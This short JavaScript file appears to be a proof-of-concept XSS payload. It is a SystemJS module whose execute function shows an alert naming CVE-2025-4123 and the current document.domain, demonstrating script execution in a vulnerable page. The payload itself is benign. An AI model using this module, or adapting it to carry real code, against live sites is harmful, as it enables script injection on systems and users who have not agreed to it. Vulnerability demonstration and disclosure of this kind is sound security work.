System.register([], function () {
  return {
    execute: function () {
      alert("XSS via CVE-2025-4123 on " + document.domain);
    }
  };
});
